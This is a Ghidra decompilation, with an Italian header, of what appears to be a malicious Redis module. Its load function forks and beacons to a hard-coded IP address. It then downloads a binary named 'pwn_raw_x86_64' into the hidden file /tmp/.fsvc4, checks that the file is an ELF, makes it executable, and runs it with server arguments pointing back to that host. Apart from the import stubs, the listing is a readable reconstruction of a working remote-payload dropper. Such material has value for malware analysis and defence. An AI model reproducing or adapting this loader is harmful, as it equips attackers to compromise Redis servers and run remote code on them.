/*
 * Decompilato con Ghidra 11.4.3
 * Programma: redis_v6c3fe215_so
 * Architettura: x86:LE:64:default
 * Filtro funzioni: .*
 */

// ---- _init @ 00101000 ----

int _init(EVP_PKEY_CTX *ctx)

{
  undefined *puVar1;
  
  puVar1 = PTR___gmon_start___00103fd0;
  if (PTR___gmon_start___00103fd0 != (undefined *)0x0) {
    puVar1 = (undefined *)(*(code *)PTR___gmon_start___00103fd0)();
  }
  return (int)puVar1;
}

// ---- FUN_00101020 @ 00101020 ----

void FUN_00101020(void)

{
  (*(code *)PTR_00103ff8)();
  return;
}

// ---- unlink @ 00101030 ----
int unlink(char *__name)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_unlink_00104000)();
  return iVar1;
}

// ---- _exit @ 00101040 ----
void _exit(int __status)

{
  (*(code *)PTR__exit_00104008)();
  return;
}

// ---- setsockopt @ 00101050 ----
int setsockopt(int __fd,int __level,int __optname,void *__optval,socklen_t __optlen)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_setsockopt_00104010)();
  return iVar1;
}

// ---- write @ 00101060 ----
ssize_t write(int __fd,void *__buf,size_t __n)

{
  ssize_t sVar1;
  
  sVar1 = (*(code *)PTR_write_00104018)();
  return sVar1;
}

// ---- snprintf @ 00101070 ----
int snprintf(char *__s,size_t __maxlen,char *__format,...)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_snprintf_00104020)();
  return iVar1;
}

// ---- close @ 00101080 ----
int close(int __fd)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_close_00104028)();
  return iVar1;
}

// ---- read @ 00101090 ----
ssize_t read(int __fd,void *__buf,size_t __nbytes)

{
  ssize_t sVar1;
  
  sVar1 = (*(code *)PTR_read_00104030)();
  return sVar1;
}

// ---- execve @ 001010a0 ----
int execve(char *__path,char **__argv,char **__envp)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_execve_00104038)();
  return iVar1;
}

// ---- inet_addr @ 001010b0 ----
in_addr_t inet_addr(char *__cp)

{
  in_addr_t iVar1;
  
  iVar1 = (*(code *)PTR_inet_addr_00104040)();
  return iVar1;
}

// ---- chmod @ 001010c0 ----
int chmod(char *__file,__mode_t __mode)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_chmod_00104048)();
  return iVar1;
}

// ---- open @ 001010d0 ----
int open(char *__file,int __oflag,...)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_open_00104050)();
  return iVar1;
}

// ---- connect @ 001010e0 ----
int connect(int __fd,sockaddr *__addr,socklen_t __len)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_connect_00104058)();
  return iVar1;
}

// ---- fork @ 001010f0 ----
__pid_t fork(void)

{
  __pid_t _Var1;
  
  _Var1 = (*(code *)PTR_fork_00104060)();
  return _Var1;
}

// ---- socket @ 00101100 ----
int socket(int __domain,int __type,int __protocol)

{
  int iVar1;
  
  iVar1 = (*_DAT_00104068)();
  return iVar1;
}

// ---- __cxa_finalize @ 00101110 ----

void __cxa_finalize(void)

{
  (*(code *)PTR___cxa_finalize_00103fe0)();
  return;
}

// ---- deregister_tm_clones @ 00101120 ----
void deregister_tm_clones(void)

{
  return;
}

// ---- register_tm_clones @ 00101150 ----
void register_tm_clones(void)

{
  return;
}

// ---- __do_global_dtors_aux @ 00101190 ----

void __do_global_dtors_aux(void)

{
  if (completed_0 == '\0') {
    if (PTR___cxa_finalize_00103fe0 != (undefined *)0x0) {
      __cxa_finalize(__dso_handle);
    }
    deregister_tm_clones();
    completed_0 = 1;
    return;
  }
  return;
}

// ---- frame_dummy @ 001011d0 ----

void frame_dummy(void)

{
  register_tm_clones();
  return;
}

// ---- dial @ 001011e0 ----
int dial(ushort param_1)

{
  int __fd;
  in_addr_t iVar1;
  int iVar2;
  sockaddr local_38;
  undefined8 local_28;
  undefined8 uStack_20;
  
  __fd = socket(2,1,0);
  if (-1 < __fd) {
    local_38.sa_data._0_2_ = param_1 << 8 | param_1 >> 8;
    local_38.sa_family = 2;
    local_38.sa_data[2] = '\0';
    local_38.sa_data[3] = '\0';
    local_38.sa_data[4] = '\0';
    local_38.sa_data[5] = '\0';
    local_38.sa_data[6] = '\0';
    local_38.sa_data[7] = '\0';
    local_38.sa_data[8] = '\0';
    local_38.sa_data[9] = '\0';
    local_38.sa_data[10] = '\0';
    local_38.sa_data[0xb] = '\0';
    local_38.sa_data[0xc] = '\0';
    local_38.sa_data[0xd] = '\0';
    iVar1 = inet_addr("94.183.208.26");
    local_38.sa_data._2_4_ = iVar1;
    local_28 = _DAT_001021f0;
    uStack_20 = _UNK_001021f8;
    setsockopt(__fd,1,0x14,&local_28,0x10);
    setsockopt(__fd,1,0x15,&local_28,0x10);
    iVar2 = connect(__fd,&local_38,0x10);
    if (iVar2 == 0) {
      return __fd;
    }
    close(__fd);
  }
  return -1;
}

// ---- ping @ 001012b0 ----

void ping(undefined8 param_1)

{
  int __fd;
  int iVar1;
  ssize_t sVar2;
  undefined1 auStack_168 [128];
  char local_e8 [208];
  
  __fd = dial(0x46b3);
  if (-1 < __fd) {
    iVar1 = snprintf(local_e8,200,"GET /%s HTTP/1.0\r\nHost: %s\r\nConnection: close\r\n\r\n",
                     param_1,"94.183.208.26");
    if (0 < iVar1) {
      write(__fd,local_e8,(long)iVar1);
    }
    do {
      sVar2 = read(__fd,auStack_168,0x80);
    } while (0 < sVar2);
    close(__fd);
  }
  return;
}

// ---- RedisModule_OnLoad @ 00101340 ----

undefined8 RedisModule_OnLoad(undefined8 *param_1)

{
  char cVar1;
  bool bVar2;
  __pid_t _Var3;
  int iVar4;
  int __fd;
  ssize_t sVar5;
  size_t __n;
  size_t sVar6;
  long lVar7;
  uint uVar8;
  uint uVar9;
  undefined1 *__buf;
  long local_c0;
  code *local_b0;
  char *local_a8;
  char *pcStack_a0;
  undefined8 local_98;
  undefined8 local_88;
  char *pcStack_80;
  char *local_78;
  char *pcStack_70;
  undefined *local_68;
  char *pcStack_60;
  char *local_58;
  char *pcStack_50;
  char *local_48;
  undefined8 local_40;
  
  if (param_1 == (undefined8 *)0x0) {
    return 1;
  }
  if ((code *)*param_1 != (code *)0x0) {
    local_b0 = (code *)0x0;
    (*(code *)*param_1)("RedisModule_SetModuleAttribs",&local_b0);
    if (local_b0 != (code *)0x0) {
      (*local_b0)(param_1,"helper",1);
      _Var3 = fork();
      if (_Var3 != 0) {
        return 0;
      }
      ping("rmod1");
      iVar4 = dial(0x1bb);
      if ((-1 < iVar4) || (iVar4 = dial(0x50), -1 < iVar4)) {
        sVar5 = write(iVar4,
                      "GET /pwn_raw_x86_64 HTTP/1.0\r\nHost: 94.183.208.26\r\nConnection: close\r\n\r\n"
                      ,0x48);
        if ((sVar5 < 0) || (__fd = open("/tmp/.fsvc4",0x241,0x1ed), __fd < 0)) {
          close(iVar4);
        }
        else {
          bVar2 = false;
          local_a8 = (char *)((ulong)local_a8 & 0xffffffff00000000);
          local_c0 = 0;
          uVar9 = 0;
LAB_0010144f:
          __n = read(iVar4,&buf_0,0x10000);
          if (0 < (long)__n) {
            __buf = &buf_0;
            if (bVar2) {
LAB_00101472:
              bVar2 = true;
              sVar5 = write(__fd,__buf,__n);
              if (0 < sVar5) {
                local_c0 = local_c0 + sVar5;
              }
            }
            else {
              sVar6 = 0;
              uVar8 = uVar9;
              do {
                cVar1 = (&buf_0)[sVar6];
                *(char *)((long)&local_a8 + (ulong)(uVar8 & 3)) = cVar1;
                uVar9 = uVar8 + 1;
                if ((((3 < (int)uVar9) && (*(char *)((long)&local_a8 + (ulong)(uVar9 & 3)) == '\r'))
                    && (*(char *)((long)&local_a8 + (ulong)(uVar8 - 2 & 3)) == '\n')) &&
                   ((*(char *)((long)&local_a8 + (ulong)(uVar8 - 1 & 3)) == '\r' && (cVar1 == '\n'))
                   )) {
                  bVar2 = true;
                  lVar7 = (long)((int)sVar6 + 1);
                  if (lVar7 < (long)__n) {
                    __n = __n - lVar7;
                    __buf = &buf_0 + lVar7;
                    goto LAB_00101472;
                  }
                  break;
                }
                sVar6 = sVar6 + 1;
                uVar8 = uVar9;
              } while (__n != sVar6);
            }
            goto LAB_0010144f;
          }
          close(__fd);
          close(iVar4);
          if (39999 < local_c0) {
            iVar4 = open("/tmp/.fsvc4",0);
            if (iVar4 < 0) goto LAB_0010169d;
            local_88 = (char *)((ulong)local_88 & 0xffffffff00000000);
            sVar5 = read(iVar4,&local_88,4);
            if (sVar5 == 4) {
              close(iVar4);
              if ((((char)local_88 == '\x7f') && (local_88._1_1_ == 'E')) &&
                 ((local_88._2_1_ == 'L' && (local_88._3_1_ == 'F')))) {
                chmod("/tmp/.fsvc4",0x1ed);
                ping("rmod2_dlok");
                local_98 = 0;
                local_88 = "/tmp/.fsvc4";
                pcStack_80 = "--server";
                local_78 = "94.183.208.26:9000,94.183.208.26:443";
                pcStack_70 = "--key";
                local_48 = "--quiet";
                local_68 = &DAT_00102158;
                pcStack_60 = "--tag";
                local_40 = 0;
                local_58 = "redis";
                pcStack_50 = "--no-sync";
                local_a8 = "PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin";
                pcStack_a0 = "HOME=/tmp";
                execve("/tmp/.fsvc4",(char **)&local_88,&local_a8);
                ping();
                _exit(0);
              }
            }
            else {
              close(iVar4);
            }
          }
          unlink("/tmp/.fsvc4");
        }
      }
LAB_0010169d:
      ping();
      _exit(0);
    }
  }
  return 1;
}

// ---- _fini @ 001016c8 ----

void _fini(void)

{
  return;
}

// ---- unlink @ 00115000 ----
int unlink(char *__name)

{
                    /* unlink@GLIBC_2.2.5 */
  halt_baddata();
}

// ---- _ITM_deregisterTMCloneTable @ 00115008 ----
void _ITM_deregisterTMCloneTable(void)

{
  halt_baddata();
}

// ---- _exit @ 00115010 ----
void _exit(int __status)

{
                    /* _exit@GLIBC_2.2.5 */
  halt_baddata();
}

// ---- setsockopt @ 00115018 ----
int setsockopt(int __fd,int __level,int __optname,void *__optval,socklen_t __optlen)

{
                    /* setsockopt@GLIBC_2.2.5 */
  halt_baddata();
}

// ---- write @ 00115020 ----
ssize_t write(int __fd,void *__buf,size_t __n)

{
                    /* write@GLIBC_2.2.5 */
  halt_baddata();
}

// ---- snprintf @ 00115028 ----
int snprintf(char *__s,size_t __maxlen,char *__format,...)

{
                    /* snprintf@GLIBC_2.2.5 */
  halt_baddata();
}

// ---- close @ 00115030 ----
int close(int __fd)

{
                    /* close@GLIBC_2.2.5 */
  halt_baddata();
}

// ---- read @ 00115038 ----
ssize_t read(int __fd,void *__buf,size_t __nbytes)

{
                    /* read@GLIBC_2.2.5 */
  halt_baddata();
}

// ---- execve @ 00115040 ----
int execve(char *__path,char **__argv,char **__envp)

{
                    /* execve@GLIBC_2.2.5 */
  halt_baddata();
}

// ---- inet_addr @ 00115048 ----
in_addr_t inet_addr(char *__cp)

{
                    /* inet_addr@GLIBC_2.2.5 */
  halt_baddata();
}

// ---- __gmon_start__ @ 00115050 ----
void __gmon_start__(void)

{
  halt_baddata();
}

// ---- chmod @ 00115058 ----
int chmod(char *__file,__mode_t __mode)

{
                    /* chmod@GLIBC_2.2.5 */
  halt_baddata();
}

// ---- open @ 00115060 ----
int open(char *__file,int __oflag,...)

{
                    /* open@GLIBC_2.2.5 */
  halt_baddata();
}

// ---- connect @ 00115068 ----
int connect(int __fd,sockaddr *__addr,socklen_t __len)

{
                    /* connect@GLIBC_2.2.5 */
  halt_baddata();
}

// ---- _ITM_registerTMCloneTable @ 00115070 ----
void _ITM_registerTMCloneTable(void)

{
  halt_baddata();
}

// ---- __cxa_finalize @ 00115078 ----
void __cxa_finalize(void)

{
                    /* __cxa_finalize@GLIBC_2.2.5 */
  halt_baddata();
}

// ---- fork @ 00115080 ----
__pid_t fork(void)

{
                    /* fork@GLIBC_2.2.5 */
  halt_baddata();
}

// ---- socket @ 00115088 ----
int socket(int __domain,int __type,int __protocol)

{
                    /* socket@GLIBC_2.2.5 */
  halt_baddata();
}
